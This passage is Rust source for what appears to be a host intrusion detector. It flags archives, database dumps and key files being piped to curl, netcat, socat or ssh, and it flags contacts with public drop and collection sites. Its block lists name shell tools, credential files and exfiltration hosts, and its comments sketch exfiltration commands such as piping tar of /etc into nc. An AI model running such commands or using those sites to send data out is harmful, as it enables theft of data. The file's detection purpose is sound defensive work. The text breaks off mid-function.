//! Packed files that leave this host: what the programs that can send files
//! were told to send, and to whom.
//!
//! They are gone within a moment. So what only shows while they run (which
//! pipe they read, which file lies behind their standard input) is noted as
//! they start, and put together in the next pass.

use super::arguments::Told;
use super::code;
use super::places::{self, Places};
use super::starts::{arguments, called};
use super::{shown, without_numbers, Memory};
use crate::detect::procs::{self, Captured};
use crate::util::{basename, clip};
use std::collections::{BTreeMap, HashMap};
use std::path::Path;
use std::sync::Mutex;
use std::time::{Duration, Instant};
use tripvex_common::{Finding, ProcInfo, Severity};

pub const RULE: &str = super::starts::UPLOAD_RULE;
pub const DROP_RULE: &str = "net.drop_site";

/// Those that turn many files into one, or a database into a file.
pub const PACKERS: &[&str] = &[
    "tar",
    "bsdtar",
    "gzip",
    "pigz",
    "bzip2",
    "pbzip2",
    "xz",
    "pixz",
    "zstd",
    "lz4",
    "zip",
    "7z",
    "7za",
    "7zz",
    "7zr",
    "rar",
    "cpio",
    "openssl",
    "gpg",
    "gpg2",
    "age",
    "mysqldump",
    "mariadb-dump",
    "pg_dump",
    "pg_dumpall",
    "mongodump",
    "sqlite3",
    "dd",
    "base64",
    "cat",
    "ar",
];
/// Those that only hand on what they read.
pub const PASSERS: &[&str] = &["tee", "pv", "head", "tail", "mbuffer", "buffer", "xxd"];
/// Those that send what they read.
pub const SENDERS: &[&str] = &[
    "curl",
    "wget",
    "nc",
    "ncat",
    "netcat",
    "nc.openbsd",
    "nc.traditional",
    "socat",
    "telnet",
    "openssl",
    "ssh",
    "scp",
    "sftp",
    "rsync",
];
/// Backups and deployments go this way every day, to a host that has to let
/// them in.
const LOGS_IN: &[&str] = &["ssh", "scp", "sftp", "rsync"];

// ------------------------------------------------------- what it was told

/// What a program was told to send, and to whom.
#[derive(Clone, Debug, Default, PartialEq)]
struct Sends {
    files: Vec<String>,
    /// What comes in through its standard input.
    input: bool,
    /// What comes in through another descriptor: `curl -T <(tar c /etc)`.
    descriptor: Option<u8>,
    /// The command it starts to get what it sends.
    from: Option<String>,
    hosts: Vec<String>,
    /// Hosts it goes through, or takes in place of the one it names.
    via: Vec<String>,
}

impl Sends {
    fn file(&mut self, f: &str) {
        let f = f.trim_matches(['"', '\'']);
        match f {
            "" => {}
            "-" | "." | "/dev/stdin" | "/dev/fd/0" | "/proc/self/fd/0" => self.input = true,
            _ => {
                let fd = f
                    .strip_prefix("/dev/fd/")
                    .or(f.strip_prefix("/proc/self/fd/"));
                if let Some(fd) = fd.and_then(|n| n.parse().ok()) {
                    self.descriptor = Some(fd);
                } else if self.files.len() < 16 {
                    self.files.push(f.to_string());
                }
            }
        }
    }

    fn host(&mut self, h: &str) {
        let h = host(h);
        if !h.is_empty() && self.hosts.len() < 8 && !self.hosts.contains(&h) {
            self.hosts.push(h);
        }
    }

    fn through(&mut self, h: &str) {
        let h = host(h);
        if !h.is_empty() && self.via.len() < 8 {
            self.via.push(h);
        }
    }

    fn to(&self) -> String {
        clip(&self.hosts.join(", "), 200)
    }
}

/// The host in an address, without a user or a password that may be there too.
pub fn host(u: &str) -> String {
    let u = u.split_once("://").map_or(u, |(_, r)| r);
    let u = u.split(['/', '?', '#']).next().unwrap_or("");
    let u = u.rsplit('@').next().unwrap_or("");
    let h = if u.starts_with('[') {
        u.split_inclusive(']').next().unwrap_or("")
    } else if u.matches(':').count() > 1 {
        u // an IPv6 address
    } else {
        u.split(':').next().unwrap_or("")
    };
    // (No name is longer. What counts most stands at its end.)
    clip(&h.to_ascii_lowercase(), 253)
}

/// Is this word an address? It has no `https://`, and in a command line that
/// is all there is, a word can be anything: part of a header, a token.
pub(super) fn like_a_host(w: &str) -> bool {
    let h = host(w);
    let port = w
        .split(['/', '?'])
        .next()
        .and_then(|a| a.rsplit_once(':'))
        .is_some_and(|(_, p)| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()));
    let last = h.rsplit('.').next().unwrap_or("");
    let plain = h
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'));
    let named = h.contains('.')
        && (2..=24).contains(&last.len())
        && last.bytes().all(|b| b.is_ascii_alphabetic());
    let number = h.parse::<std::net::Ipv4Addr>().is_ok() || h.starts_with('[');
    !h.is_empty()
        && (number || plain && (named || port || h == "localhost"))
        && (!worth_sending(w) || w.contains(['/', ':']))
}

/// One step through a command line.
pub(super) enum Word<'a> {
    /// An option, by its name without dashes, and its value if it takes one.
    Option(&'a str, &'a str),
    Plain(&'a str),
}

/// Read options as getopt (and curl) do: `-sSfT x`, `-Tx`, `--upload-file x`,
/// `--upload-file=x`. `short` and `long` are those with a value. Ends when
/// `each` says so.
pub(super) fn options<'a>(
    args: &[&'a str],
    short: &str,
    long: &[&str],
    mut each: impl FnMut(Word<'a>) -> bool,
) {
    /// May be shortened, and matter too much to miss it.
    const SHORTENED: &[&str] = &[
        "upload-file",
        "data-binary",
        "data-urlencode",
        "post-file",
        "body-file",
    ];
    let mut it = args.iter().copied();
    let mut only_words = false;
    while let Some(a) = it.next() {
        let go_on = if only_words || a.len() < 2 || !a.starts_with('-') {
            each(Word::Plain(a))
        } else if a == "--" {
            only_words = true;
            true
        } else if let Some(o) = a.strip_prefix("--") {
            let (name, value) = match o.split_once('=') {
                Some((n, v)) => (n, Some(v)),
                None => (o, None),
            };
            let full = SHORTENED
                .iter()
                .find(|l| name.len() >= 5 && l.starts_with(name) && long.contains(l));
            let name = full.copied().unwrap_or(name);
            let takes = long.contains(&name);
            let value = value.or_else(|| takes.then(|| it.next()).flatten());
            each(Word::Option(name, value.unwrap_or("")))
        } else {
            let mut go_on = true;
            for (i, o) in a.char_indices().skip(1) {
                let end = i + o.len_utf8();
                let name = &a[i..end];
                if short.contains(o) {
                    let value = Some(&a[end..]).filter(|v| !v.is_empty());
                    let value = value.or_else(|| it.next()).unwrap_or("");
                    go_on = each(Word::Option(name, value));
                    break;
                }
                go_on = each(Word::Option(name, ""));
                if !go_on {
                    break;
                }
            }
            go_on
        };
        if !go_on {
            return;
        }
    }
}

fn curl(args: &[&str]) -> Sends {
    let mut s = Sends::default();
    let mut words = Vec::new();
    // `name@file`, unless it is `name=text@more`
    let named = |v: &str| {
        let at = v.find(['=', '@'])?;
        v[at..].strip_prefix('@').map(str::to_string)
    };
    options(
        args,
        "AbcCdDeEFHKmoPQrtTuUwxXyYz",
        &[
            "upload-file",
            "form",
            "form-string",
            "data",
            "data-ascii",
            "data-binary",
            "data-raw",
            "data-urlencode",
            "json",
            "url",
            "url-query",
            "variable",
            "config",
            "referer",
            "header",
            "user",
            "user-agent",
            "output",
            "output-dir",
            "request",
            "request-target",
            "max-time",
            "connect-timeout",
            "retry",
            "retry-delay",
            "retry-max-time",
            "resolve",
            "connect-to",
            "proxy",
            "preproxy",
            "proxy1.0",
            "socks4",
            "socks4a",
            "socks5",
            "socks5-hostname",
            "proxy-user",
            "proxy-header",
            "noproxy",
            "cacert",
            "capath",
            "cert",
            "cert-type",
            "key",
            "key-type",
            "pass",
            "cookie",
            "cookie-jar",
            "write-out",
            "range",
            "limit-rate",
            "interface",
            "local-port",
            "dump-header",
            "ciphers",
            "tls13-ciphers",
            "tls-max",
            "unix-socket",
            "abstract-unix-socket",
            "dns-servers",
            "doh-url",
            "pinnedpubkey",
            "speed-limit",
            "speed-time",
            "time-cond",
            "stderr",
            "trace",
            "trace-ascii",
            "max-redirs",
            "max-filesize",
            "parallel-max",
            "rate",
            "aws-sigv4",
            "oauth2-bearer",
            "netrc-file",
            "ftp-port",
            "quote",
            "mail-from",
            "mail-rcpt",
            "expect100-timeout",
            "keepalive-time",
            "continue-at",
            "crlfile",
            "engine",
            "etag-compare",
            "etag-save",
        ],
        |w| {
            match w {
                Word::Plain(w) | Word::Option("url", w) => words.push(w),
                // `-T "{a.tgz,b.tgz}"`
                Word::Option("T" | "upload-file", v) => v
                    .trim_matches(['{', '}'])
                    .split(',')
                    .for_each(|f| s.file(f)),
                Word::Option("F" | "form", v) => {
                    let v = v.split_once('=').map_or("", |(_, v)| v.trim_matches('"'));
                    if let Some(f) = v.strip_prefix(['@', '<']) {
                        let f = f.split(';').next().unwrap_or("");
                        f.split(',').for_each(|f| s.file(f));
                    }
                }
                Word::Option("d" | "data" | "data-ascii" | "data-binary" | "json", v) => {
                    if let Some(f) = v.strip_prefix('@') {
                        s.file(f);
                    }
                }
                Word::Option("data-urlencode" | "url-query" | "variable", v) => {
                    if let Some(f) = named(v) {
                        s.file(&f);
                    }
                }
                // What is in it is not known. With something packed on its
                // standard input there is little doubt.
                Word::Option("K" | "config", _) => s.input = true,
                Word::Option(
                    "x" | "proxy" | "preproxy" | "proxy1.0" | "socks4" | "socks4a" | "socks5"
                    | "socks5-hostname",
                    v,
                ) => s.through(v),
                // name:port:address, name:port:other:port
                Word::Option("resolve", v) => {
                    s.through(v.splitn(3, ':').nth(2).unwrap_or(""));
                }
                Word::Option("connect-to", v) => {
                    let other = v.splitn(3, ':').nth(2).unwrap_or("");
                    s.through(other);
                }
                Word::Option(..) => {}
            }
            true
        },
    );
    addresses(&mut s, &words);
    s
}

/// Which of the words are addresses: those that say so, else the last that
/// looks like one.
fn addresses(s: &mut Sends, words: &[&str]) {
    let full: Vec<&&str> = words.iter().filter(|w| w.contains("://")).collect();
    if full.is_empty() {
        if let Some(w) = words.iter().rev().find(|w| like_a_host(w)) {
            s.host(w);
        }
    }
    full.into_iter().for_each(|w| s.host(w));
}

fn wget(args: &[&str]) -> Sends {
    let mut s = Sends::default();
    let mut words = Vec::new();
    options(
        args,
        "oaeBiOTwQPUlADRIXt",
        &[
            "post-file",
            "body-file",
            "post-data",
            "body-data",
            "method",
            "header",
            "user",
            "password",
            "http-user",
            "http-password",
            "output-document",
            "output-file",
            "append-output",
            "execute",
            "tries",
            "timeout",
            "wait",
            "directory-prefix",
            "user-agent",
            "referer",
            "load-cookies",
            "save-cookies",
            "ca-certificate",
            "certificate",
            "private-key",
            "base",
            "input-file",
            "limit-rate",
            "max-redirect",
            "level",
            "accept",
            "reject",
            "domains",
            "bind-address",
        ],
        |w| {
            match w {
                Word::Plain(w) => words.push(w),
                Word::Option("post-file" | "body-file", v) => s.file(v),
                Word::Option("e" | "execute", v) => {
                    if let Some((_, p)) = v.split_once("proxy=") {
                        s.through(p);
                    }
                }
                Word::Option(..) => {}
            }
            true
        },
    );
    addresses(&mut s, &words);
    s
}

fn netcat(args: &[&str]) -> Sends {
    let mut s = Sends {
        input: true,
        ..Default::default()
    };
    let mut words = Vec::new();
    let (mut listens, mut port) = (false, "");
    options(
        args,
        "eIiMmOoPpqsTVWwXxgG",
        &[
            "proxy",
            "proxy-type",
            "proxy-auth",
            "exec",
            "sh-exec",
            "lua-exec",
            "wait",
            "idle-timeout",
            "delay",
            "source",
            "source-port",
            "output",
            "hex-dump",
            "max-conns",
            "allow",
            "deny",
        ],
        |w| {
            match w {
                Word::Plain(w) => words.push(w),
                Word::Option("x" | "proxy", v) => s.through(v),
                Word::Option("l" | "listen", _) => listens = true,
                Word::Option("p" | "source-port", v) => port = v,
                // Only tests a port, stays on this host, or reads nothing.
                Word::Option("z" | "U" | "unixsock" | "d", _) => s.input = false,
                Word::Option(..) => {}
            }
            true
        },
    );
    if listens {
        let port = words.last().copied().unwrap_or(port);
        s.hosts = vec![format!("whoever connects to port {}", clip(port, 10))];
    } else if let Some(h) = words.first() {
        s.host(h);
    }
    s
}

fn openssl(args: &[&str]) -> Sends {
    let mut s = Sends::default();
    if args.first() != Some(&"s_client") {
        return s;
    }
    s.input = true;
    let value = |o: &str| {
        let at = args.iter().position(|a| a.trim_start_matches('-') == o);
        at.and_then(|i| args.get(i + 1))
    };
    if let Some(h) = value("connect").or_else(|| value("host")) {
        s.host(h);
    } else if let Some(h) = args.last().filter(|a| like_a_host(a)) {
        s.host(h);
    }
    if let Some(h) = value("proxy") {
        s.through(h);
    }
    s
}

fn socat(args: &[&str]) -> Sends {
    let mut s = Sends::default();
    for a in args.iter().filter(|a| !a.starts_with('-') || a.len() == 1) {
        let kind = a
            .split([':', ','])
            .next()
            .unwrap_or("")
            .to_ascii_lowercase();
        let rest = a.get(kind.len() + 1..).unwrap_or("");
        let rest = rest.split(',').next().unwrap_or("");
        let is = |list: &[&str]| list.iter().any(|k| kind.starts_with(k));
        if is(&["tcp", "udp", "ssl", "openssl", "dtls", "sctp"]) {
            if kind.contains("-l") || kind.contains("-recv") {
                let port = rest.split(':').next().unwrap_or("");
                s.hosts = vec![format!("whoever connects to port {}", clip(port, 10))];
            } else {
                s.host(rest);
            }
        } else if is(&["proxy", "socks"]) {
            // The proxy, then where it leads to.
            let mut h = rest.split(':');
            s.through(h.next().unwrap_or(""));
            s.host(h.next().unwrap_or(""));
        } else if is(&["file", "open", "gopen", "pipe", "fifo"]) {
            s.file(rest);
        } else if is(&["exec", "system", "shell"]) {
            let program = rest.trim_matches(['"', '\'']);
            let from = basename(program);
            if PACKERS.contains(&from) && from != "cat" {
                s.from = Some(from.to_string());
            }
        } else if matches!(kind.as_str(), "-" | "stdio" | "stdin" | "fd") {
            s.input = true;
        } else if a.starts_with(['/', '.']) {
            s.file(a.split(',').next().unwrap_or(""));
        }
    }
    if s.hosts.is_empty() {
        return Sends::default(); // nothing leaves this host
    }
    s
}

fn ssh(args: &[&str]) -> Sends {
    let mut s = Sends {
        input: true,
        ..Default::default()
    };
    options(args, "BbcDEeFIiJLlmOopPQRSWw", &[], |w| {
        match w {
            // What follows is the command over there.
            Word::Plain(h) => {
                s.host(h);
                return false;
            }
            Word::Option("n" | "N" | "f" | "O" | "Q" | "V", _) => s.input = false,
            Word::Option("W", h) => s.host(h),
            Word::Option("J", h) => s.through(h),
            Word::Option(..) => {}
        }
        true
    });
    s
}

/// `user@host:path`, `host::module`, `scp://host/path`: not a file of this
/// host.
fn remote(w: &str) -> bool {
    w.contains("://")
        || w.split_once(':')
            .is_some_and(|(h, _)| !h.is_empty() && !h.contains('/'))
}

fn copies(args: &[&str], short: &str, long: &[&str]) -> Sends {
    let mut s = Sends::default();
    let mut words = Vec::new();
    let mut serves = false;
    options(args, short, long, |w| {
        match w {
            Word::Plain(w) => words.push(w),
            Word::Option("server", _) => serves = true,
            Word::Option("J", h) => s.through(h),
            Word::Option(..) => {}
        }
        true
    });
    let Some(to) = words.pop().filter(|w| remote(w) && !serves) else {
        return Sends::default();
    };
    // (`host::module`)
    let host = to.split_once("::").filter(|_| !to.contains("://"));
    s.host(host.map_or(to, |(h, _)| h));
    for f in words.iter().filter(|w| !remote(w)) {
        s.file(f);
    }
    s
}

/// `None`: not a program that sends, or not known what.
fn sends(p: &ProcInfo) -> Option<Sends> {
    asked(p)
        .filter(|s| s.input || s.descriptor.is_some() || s.from.is_some() || !s.files.is_empty())
}

/// The same with those that only fetch, or send what stands in the command.
fn asked(p: &ProcInfo) -> Option<Sends> {
    let args = arguments(p);
    if args.is_empty() {
        return None;
    }
    Some(match called(p).as_str() {
        "curl" => curl(&args),
        "wget" => wget(&args),
        "nc" | "ncat" | "netcat" | "nc.openbsd" | "nc.traditional" => netcat(&args),
        "telnet" => {
            let mut s = Sends {
                input: true,
                ..Default::default()
            };
            options(&args, "bekKlnSX", &[], |w| match w {
                Word::Plain(h) => {
                    s.host(h);
                    false
                }
                Word::Option(..) => true,
            });
            s
        }
        "openssl" => openssl(&args),
        "socat" => socat(&args),
        "ssh" => ssh(&args),
        "scp" => copies(&args, "cDFiJloPSX", &[]),
        "rsync" => copies(
            &args,
            "efBTM",
            &[
                "rsh",
                "exclude",
                "include",
                "exclude-from",
                "include-from",
                "files-from",
                "filter",
                "timeout",
                "contimeout",
                "port",
                "password-file",
                "bwlimit",
                "log-file",
                "out-format",
                "temp-dir",
                "partial-dir",
                "link-dest",
                "compare-dest",
                "copy-dest",
                "backup-dir",
                "suffix",
                "max-size",
                "min-size",
                "chown",
                "chmod",
                "rsync-path",
                "block-size",
            ],
        ),
        // What it copies is in a file with commands.
        "sftp" => {
            let mut s = Sends::default();
            let mut batch = false;
            options(&args, "BbcDFiJloPRSsX", &[], |w| {
                match w {
                    Word::Option("b", f) => {
                        batch = true;
                        s.file(f);
                    }
                    Word::Option("J", h) => s.through(h),
                    Word::Option(..) => {}
                    Word::Plain(h) => {
                        s.host(h);
                        return false;
                    }
                }
                true
            });
            s.input |= !batch;
            s
        }
        _ => return None,
    })
}

// -------------------------------------------------------------- drop sites

/// Keep what they are sent, for whoever made the address.
const COLLECT: &[&str] = &[
    "webhook.site",
    "dnshook.site",
    "pipedream.net",
    "requestbin.net",
    "requestcatcher.com",
    "requestrepo.com",
    "interact.sh",
    "interactsh.com",
    "oast.pro",
    "oast.live",
    "oast.site",
    "oast.online",
    "oast.fun",
    "oast.me",
    "burpcollaborator.net",
    "oastify.com",
];
/// Hand out files that anybody can leave there.
const HAND_OUT: &[&str] = &[
    "transfer.sh",
    "file.io",
    "0x0.st",
    "bashupload.com",
    "temp.sh",
    "x0.at",
    "chunk.io",
    "ufile.io",
    "uploadfiles.io",
    "filebin.net",
    "gofile.io",
    "catbox.moe",
];

/// Is this host one of those sites, or below one? Which, and does it collect?
fn drop_site(host: &str) -> Option<(&'static str, bool)> {
    let host = host.trim_end_matches('.');
    let is = |site: &&&str| {
        host.strip_suffix(**site)
            .is_some_and(|h| h.is_empty() || h.ends_with('.'))
    };
    let of = |list: &'static [&'static str]| list.iter().find(is).copied();
    of(COLLECT)
        .map(|s| (s, true))
        .or_else(|| of(HAND_OUT).map(|s| (s, false)))
}

/// The hosts that a program was told to contact.
fn contacts(p: &ProcInfo) -> Vec<String> {
    let name = called(p);
    let words = || p.cmdline.split_whitespace().skip(1);
    // The addresses in a program that stands in the arguments.
    let in_code = || {
        let words = p
            .cmdline
            .split(|c: char| c.is_whitespace() || "\"'`(),;<>|".contains(c));
        words.filter(|w| w.contains("://")).map(host).collect()
    };
    match name.as_str() {
        "aria2c" | "http" | "https" | "xh" | "certutil" | "bitsadmin" => {
            words().map(host).collect()
        }
        // (What is looked up can hold what is sent.)
        "dig" | "nslookup" | "host" | "drill" | "ping" => words().map(host).collect(),
        "powershell" | "pwsh" => in_code(),
        n if code::interpreter(n) => {
            let given = code::given(n, &words().collect::<Vec<_>>());
            match given {
                Some((code::Given::Code(_), _)) => in_code(),
                _ => Vec::new(),
            }
        }
        // (A shell starts these: they are judged themselves.)
        _ => asked(p).map_or_else(Vec::new, |s| [s.hosts, s.via].concat()),
    }
}

/// A program is told to contact a site where anybody can leave something for
/// somebody else, and nobody knows who.
pub fn dropped(p: &ProcInfo) -> Option<Told> {
    let (host, (site, collects)) = contacts(p)
        .into_iter()
        .find_map(|h| drop_site(&h).map(|s| (h, s)))?;
    let name = called(p);
    let (title, what) = match collects {
        true => (
            format!("{name} contacts {site}, a site that keeps what it is sent"),
            "Anybody can make an address there without an account, and read what arrives.",
        ),
        false => (
            format!("{name} contacts {site}, a site for passing on files"),
            "Anybody can put a file there without an account.",
        ),
    };
    let host = clip(&host, 200);
    let finding = procs::base(DROP_RULE, Severity::Medium, title, p)
        .detail(format!("{name} was told to contact {host}. {what} Intruders send out results and fetch scripts like this; a server has few reasons to. Developers who test something do it too: each site is reported once for each user and program."))
        .ev("destination", &host)
        .ev("site", site);
    let key = format!("{name}|{site}");
    Some(Told {
        finding,
        key,
        hide: Vec::new(),
    })
}

// ------------------------------------------------------------ what is packed

/// Archives, dumps, keys: by the name.
pub fn worth_sending(file: &str) -> bool {
    const ENDS: &[&str] = &[
        ".tar", ".tgz", ".tbz", ".tbz2", ".txz", ".tzst", ".tar.gz", ".tar.bz2", ".tar.xz",
        ".tar.zst", ".tar.lz4", ".zip", ".7z", ".rar", ".cpio", ".sql", ".sql.gz", ".sql.xz",
        ".sql.zst", ".sql.bz2", ".dump", ".bak", ".db", ".sqlite", ".sqlite3", ".kdbx", ".pem",
        ".key", ".gpg", ".enc", ".ova", ".vmdk", ".qcow2", ".pfx", ".p12",
    ];
    let f = file.to_ascii_lowercase();
    let name = basename(&f);
    let packed = |n: &str| ENDS.iter().any(|e| n.ends_with(e));
    // One part of an archive: x.tar.gz.partaa, x.tar.gz.ab, x.7z.001
    let part = || {
        let (whole, end) = name.rsplit_once('.')?;
        let digits =
            |s: &str| !s.is_empty() && s.len() <= 5 && s.bytes().all(|b| b.is_ascii_digit());
        let letters =
            |s: &str| matches!(s.len(), 2 | 3) && s.bytes().all(|b| b.is_ascii_lowercase());
        let counted = digits(end)
            || letters(end)
                && (end.len() == 2 || end.starts_with('a') && end[1..].starts_with('a'))
            || end
                .strip_prefix("part")
                .is_some_and(|e| digits(e) || letters(e))
            || end.strip_prefix(['z', 'r', 'p']).is_some_and(digits);
        (counted && packed(whole)).then_some(())
    };
    packed(name)
        || part().is_some()
        || matches!(
            name,
            "shadow" | "passwd" | "credentials" | "id_rsa" | "id_ed25519" | "id_ecdsa" | "ntds.dit"
        )
}

/// How much of a file is looked at.
const HEAD: u64 = 512;

/// What a file is, by its first bytes, whatever it is called.
fn kind_of(name: &str, head: &[u8]) -> Option<&'static str> {
    // These are zip files (or have gzip in them) by their nature, and say
    // what they are.
    const NO_ARCHIVE: &[&str] = &[
        "docx", "xlsx", "pptx", "odt", "ods", "odp", "jar", "war", "ear", "apk", "aab", "ipa",
        "epub", "whl", "nupkg", "vsix", "xpi", "crx", "crate", "svgz", "deb", "rpm",
    ];
    const STARTS: &[(&[u8], &str)] = &[
        (b"\x1f\x8b", "gzip"),
        (b"PK\x03\x04", "zip"),
        (b"\xfd7zXZ\0", "xz"),
        (b"\x28\xb5\x2f\xfd", "zstd"),
        (b"BZh", "bzip2"),
        (b"7z\xbc\xaf\x27\x1c", "7z"),
        (b"Rar!\x1a\x07", "rar"),
        (b"\x04\x22\x4d\x18", "lz4"),
        (b"LZIP", "lzip"),
        (b"070701", "cpio"),
        (b"Salted__", "openssl"),
        (b"age-encryption.org/", "age"),
        (b"-----BEGIN PGP MESSAGE", "gpg"),
        (b"SQLite format 3\0", "SQLite database"),
        (b"PGDMP", "database dump"),
        (b"-- MySQL dump", "database dump"),
        (b"-- MariaDB dump", "database dump"),
        (b"/*M!999999", "database dump"),
        (b"-- PostgreSQL database", "database dump"),
        (b"--\n-- PostgreSQL database", "database dump"),
        (b"PRAGMA foreign_keys=OFF;\nBEGIN", "database dump"),
        (b"root:$", "password hashes"),
        (b"root:x:0:0:", "accounts"),
    ];
    let end = basename(name).rsplit_once('.').map_or("", |(_, e)| e);
    if NO_ARCHIVE.contains(&end.to_ascii_lowercase().as_str()) {
        return None;
    }
    let start = STARTS.iter().find(|(s, _)| head.starts_with(s));
    start
        .map(|(_, k)| *k)
        .or_else(|| (head.get(257..262) == Some(b"ustar")).then_some("tar"))
}

/// Which packed file the commands for `sftp` send.
fn put(commands: &[u8]) -> Option<String> {
    let text = String::from_utf8_lossy(commands);
    text.lines().take(50).find_map(|l| {
        let mut w = l.trim_start_matches(['-', '@', ' ']).split_whitespace();
        let command = w.next()?;
        let puts = matches!(command, "put" | "mput" | "reput");
        w.find(|f| puts && worth_sending(f)).map(str::to_string)
    })
}

/// Does this really pack something, and not unpack or just greet?
fn packs(p: &ProcInfo) -> bool {
    let name = called(p);
    if !PACKERS.contains(&name.as_str()) && !PASSERS.contains(&name.as_str()) {
        return false;
    }
    // Gone before its arguments were read. What these write into a pipe is
    // nearly always something packed.
    if p.cmdline.is_empty() {
        return PACKERS.contains(&name.as_str())
            && !matches!(
                name.as_str(),
                "openssl" | "base64" | "cat" | "dd" | "sqlite3"
            );
    }
    let args = arguments(p);
    let has = |o: &str| args.contains(&o);
    // Only where it names something that is worth sending.
    let named = || inputs(&args).iter().any(|f| worth_sending(f));
    match name.as_str() {
        "openssl" => args.first().is_some_and(|a| {
            a.starts_with("enc") || a.starts_with("aes") || *a == "smime" || *a == "cms"
        }),
        "base64" => !(has("-d") || has("--decode") || has("-D")) || named(),
        "gzip" | "bzip2" | "xz" | "zstd" | "lz4" | "pigz" | "pbzip2" | "pixz" => {
            let unpacks = |a: &&str| {
                matches!(*a, "--decompress" | "--uncompress" | "--test" | "--list")
                    || a.starts_with('-') && !a.starts_with("--") && a.contains(['d', 't'])
            };
            !args.iter().any(unpacks) || named()
        }
        "dd" => named() || args.iter().any(|a| whole_disk(a)),
        "cat" | "sqlite3" => named(),
        "tar" | "bsdtar" => {
            let first = args
                .first()
                .map(|a| a.trim_start_matches('-'))
                .unwrap_or("");
            has("--create")
                || (!args.first().is_some_and(|a| a.starts_with("--")) && first.contains('c'))
        }
        n if PASSERS.contains(&n) => named(),
        _ => true,
    }
}

/// `dd if=/dev/sda`
fn whole_disk(arg: &str) -> bool {
    arg.strip_prefix("if=/dev/").is_some_and(|d| {
        [
            "sd", "hd", "vd", "xvd", "nvme", "mmcblk", "md", "dm-", "mapper/",
        ]
        .iter()
        .any(|k| d.starts_with(k))
    })
}

/// Files a program in a pipe was given by name.
fn inputs<'a>(args: &[&'a str]) -> Vec<&'a str> {
    args.iter()
        .filter(|a| !a.starts_with("of="))
        .map(|a| a.strip_prefix("if=").unwrap_or(a))
        .filter(|a| !a.starts_with('-') && !a.is_empty())
        .collect()
}

// --------------------------------------------------- noted as they start

/// No longer than this, in bytes, is what is kept of a text that others wrote.
const TEXT: usize = 300;
/// So many starts are kept, and so many of one user: nobody pushes out what
/// others did.
const MOST: usize = 512;
const EACH: usize = 128;
/// The other end of a pipe starts at the same time. This is for passes that
/// are far apart.
const KEEP: Duration = Duration::from_secs(60);

fn short(s: &str) -> String {
    let mut end = s.len().min(TEXT);
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    s[..end].to_string()
}

/// A program that packs, hands on or sends, and its input and output.
#[derive(Clone, Debug)]
pub struct End {
    /// With only the beginning of its command line.
    p: ProcInfo,
    packs: bool,
    sends: Option<Sends>,
    /// The pipes, by the kernel's numbers.
    reads: Option<u64>,
    writes: Option<u64>,
    /// Where it was started, and files it was given by names that say
    /// nothing.
    dir: String,
    files: Vec<String>,
    /// What it sends, where only the file itself told that: its name, and
    /// what it is.
    found: Option<(String, &'static str)>,
    /// The same for its standard input. (Whether it sends that may be known
    /// only later.)
    input: Option<(String, &'static str)>,
    /// The files it was given have been looked into.
    looked: bool,
    /// The other end is known, and it is nothing.
    settled: bool,
    at: Instant,
}

impl End {
    fn of(p: &ProcInfo, reads: Option<u64>, writes: Option<u64>) -> End {
        let mut e = End {
            p: ProcInfo {
                cmdline: String::new(),
                shell: None,
                ..p.clone()
            },
            packs: false,
            sends: None,
            reads,
            writes,
            dir: String::new(),
            files: Vec::new(),
            found: None,
            input: None,
            looked: false,
            settled: false,
            at: Instant::now(),
        };
        e.read(p);
        e
    }

    /// Take from the command line what is needed later.
    fn read(&mut self, p: &ProcInfo) {
        self.packs = packs(p);
        self.sends = sends(p);
        if self.sends.is_none() && !self.packs {
            let args = arguments(p);
            let files = inputs(&args).into_iter().take(4);
            self.files = files
                .filter(|f| f.len() <= TEXT)
                .map(str::to_string)
                .collect();
        }
        if let Some(s) = &mut self.sends {
            s.files.retain(|f| f.len() <= TEXT);
        }
        self.p.cmdline = short(&p.cmdline);
    }

    /// The command, or the program where that could not be read.
    fn what(&self) -> String {
        shown(match self.p.cmdline.is_empty() {
            true => &self.p.exe,
            false => &self.p.cmdline,
        })
    }
}

/// The starts of the last minute that can be one end of a pipe.
#[derive(Debug)]
pub struct Ends {
    /// The oldest first.
    all: BTreeMap<u64, End>,
    next: u64,
    /// By the pipe they write to.
    writers: BTreeMap<u64, u64>,
    users: BTreeMap<String, usize>,
    /// Files looked into for each user in this second.
    looks: BTreeMap<String, (Instant, u32)>,
}

impl Default for Ends {
    fn default() -> Ends {
        Ends::new()
    }
}

impl Ends {
    pub const fn new() -> Ends {
        Ends {
            all: BTreeMap::new(),
            next: 0,
            writers: BTreeMap::new(),
            users: BTreeMap::new(),
            looks: BTreeMap::new(),
        }
    }

    fn remove(&mut self, id: u64) -> Option<End> {
        let e = self.all.remove(&id)?;
        if let Some(w) = e.writes.filter(|w| self.writers.get(w) == Some(&id)) {
            self.writers.remove(&w);
        }
        if let Some(n) = self.users.get_mut(&e.p.user) {
            *n -= 1;
            if *n == 0 {
                self.users.remove(&e.p.user);
            }
        }
        Some(e)
    }

    fn add(&mut self, e: End) {
        let theirs = self.users.get(&e.p.user).copied().unwrap_or(0);
        let oldest = if theirs >= EACH {
            let mut all = self.all.iter();
            all.find(|(_, o)| o.p.user == e.p.user).map(|(id, _)| *id)
        } else if self.all.len() >= MOST {
            self.all.keys().next().copied()
        } else {
            None
        };
        if let Some(id) = oldest {
            self.remove(id);
        }
        self.next += 1;
        let id = self.next;
        if let Some(w) = e.writes {
            // (`(tar c /etc; echo done) | nc`: the first is what counts.)
            let packs = |i: &u64| self.all.get(i).is_some_and(|o| o.packs);
            if e.packs || !self.writers.get(&w).is_some_and(packs) {
                self.writers.insert(w, id);
            }
        }
        *self.users.entry(e.p.user.clone()).or_default() += 1;
        self.all.insert(id, e);
    }

    /// What was noted since the last pass, and what is known by now of those
    /// whose arguments could not be read in time.
    pub fn take_up(&mut self, heard: Ends, started: &[Captured]) {
        for e in heard.all.into_values() {
            self.add(e);
        }
        let unread = |e: &End| e.p.cmdline.is_empty();
        if self.all.values().any(unread) {
            let known: HashMap<(u32, u64), &ProcInfo> = started
                .iter()
                .filter(|c| !c.p.cmdline.is_empty())
                .map(|c| ((c.p.pid, c.p.start), &c.p))
                .collect();
            for e in self.all.values_mut().filter(|e| unread(e)) {
                let now = known.get(&(e.p.pid, e.p.start));
                if let Some(p) = now.filter(|p| p.exe == e.p.exe) {
                    e.read(p);
                }
            }
        }
    }

    pub fn forget(&mut self, now: Instant) {
        while let Some((id, _)) = self
            .all
            .iter()
            .next()
